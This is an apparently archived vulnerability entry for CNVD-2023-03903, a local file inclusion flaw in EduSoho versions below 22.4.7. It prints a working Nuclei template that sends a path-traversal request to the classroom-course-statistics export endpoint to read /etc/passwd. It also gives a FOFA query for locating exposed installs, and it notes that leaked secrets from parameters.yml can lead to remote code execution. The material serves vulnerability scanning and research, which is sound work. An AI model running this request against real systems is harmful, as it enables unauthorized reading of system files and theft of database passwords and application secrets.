---
title: 'CNVD-2023-03903: EduSoho < v22.4.7 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: hagzhou-kuozhi-network-technology
product: EduSoho
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-03903.yaml
biupoc_url: https://poc.biu.life/ti/YgXxhqoHVwRpHvu73NmK5A_kqLcOiowIwl3HjYxFfPV20YZTPKyh6ZMkCh5dnJbnvM4p3-J4mnxImxqh88_LLuWSkVJvyfyMhA26vGNINg9N
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-03903
- https://github.com/gobysec/GobyVuls/blob/master/CNVD-2023-03903.md
- https://www.vulncheck.com/advisories/edusoho-arbitrary-file-read-via-classroom-course-statistics
- https://avd.aliyun.com/detail?id=AVD-2023-7335
- https://s4e.io/tools/edusoho-local-file-inclusion-cnvd-2023-03903
- https://nvd.nist.gov/vuln/detail/CVE-2023-7335
- https://www.ddpoc.com/DVB-2023-5789.html
- https://pentest-tools.com/vulnerabilities-exploits/edusoho-v2247-local-file-inclusion-cnvd-2023-03903_22946
- https://github.com/edusoho/edusoho/releases/tag/v22.4.7
- https://www.edusoho.com/
---

# CNVD-2023-03903: EduSoho < v22.4.7 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YgXxhqoHVwRpHvu73NmK5A_kqLcOiowIwl3HjYxFfPV20YZTPKyh6ZMkCh5dnJbnvM4p3-J4mnxImxqh88_LLuWSkVJvyfyMhA26vGNINg9N) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：EduSoho
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The edusoho education and training system <v22.4.7 has unauthorized file reading vulnerability. Through this vulnerability, an attacker can read the contents of the config/parameters.yml file and obtain sensitive information such as the secret value saved in the file and database account password. After the secret value is obtained, an attacker can implement RCE with symfony _fragment routing.

## PoC

```yaml
id: CNVD-2023-03903

info:
  name: EduSoho < v22.4.7 - Local File Inclusion
  author: s4e-io
  severity: high
  description: |
    The edusoho education and training system <v22.4.7 has unauthorized file reading vulnerability. Through this vulnerability, an attacker can read the contents of the config/parameters.yml file and obtain sensitive information such as the secret value saved in the file and database account password. After the secret value is obtained, an attacker can implement RCE with symfony _fragment routing.
  reference:
    - https://blog.csdn.net/qq_41904294/article/details/135007351
    - https://github.com/gobysec/GobyVuls/blob/master/CNVD-2023-03903.md
  metadata:
    verified: true
    max-request: 1
    vendor: hagzhou-kuozhi-network-technology
    product: edusoho
    fofa-query: title="Powered By EduSoho" || body="Powered by <a href=\"http://www.edusoho.com/\" target=\"_blank\">EduSoho" || (body="Powered By EduSoho" && body="var app")
  tags: cnvd,cnvd2023,lfi,edushoho,vuln

http:
  - raw:
      - |
        GET /export/classroom-course-statistics?fileNames[]=../../../../../../../etc/passwd HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "root:.*:0:0:"

      - type: word
        part: content_type
        words:
          - "text/csv"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b6a4a2a2c1c72aa3e6827efc7097fc85678127ad2002ed6d54791c4c31071959022100c4e8524c2e7c7f22c9fc05997e81eb99e90b7e545146c1f03d45ed95402f39be:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2023-03903-edusoho-v22-4-7-local-file-inclusion.yaml`](../../pocs/2025/2025_cnvd-2023-03903-edusoho-v22-4-7-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2023/CNVD-2023-03903.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-03903
- https://github.com/gobysec/GobyVuls/blob/master/CNVD-2023-03903.md
- https://www.vulncheck.com/advisories/edusoho-arbitrary-file-read-via-classroom-course-statistics
- https://avd.aliyun.com/detail?id=AVD-2023-7335
- https://s4e.io/tools/edusoho-local-file-inclusion-cnvd-2023-03903
- https://nvd.nist.gov/vuln/detail/CVE-2023-7335
- https://www.ddpoc.com/DVB-2023-5789.html
- https://pentest-tools.com/vulnerabilities-exploits/edusoho-v2247-local-file-inclusion-cnvd-2023-03903_22946
- https://github.com/edusoho/edusoho/releases/tag/v22.4.7
- https://www.edusoho.com/
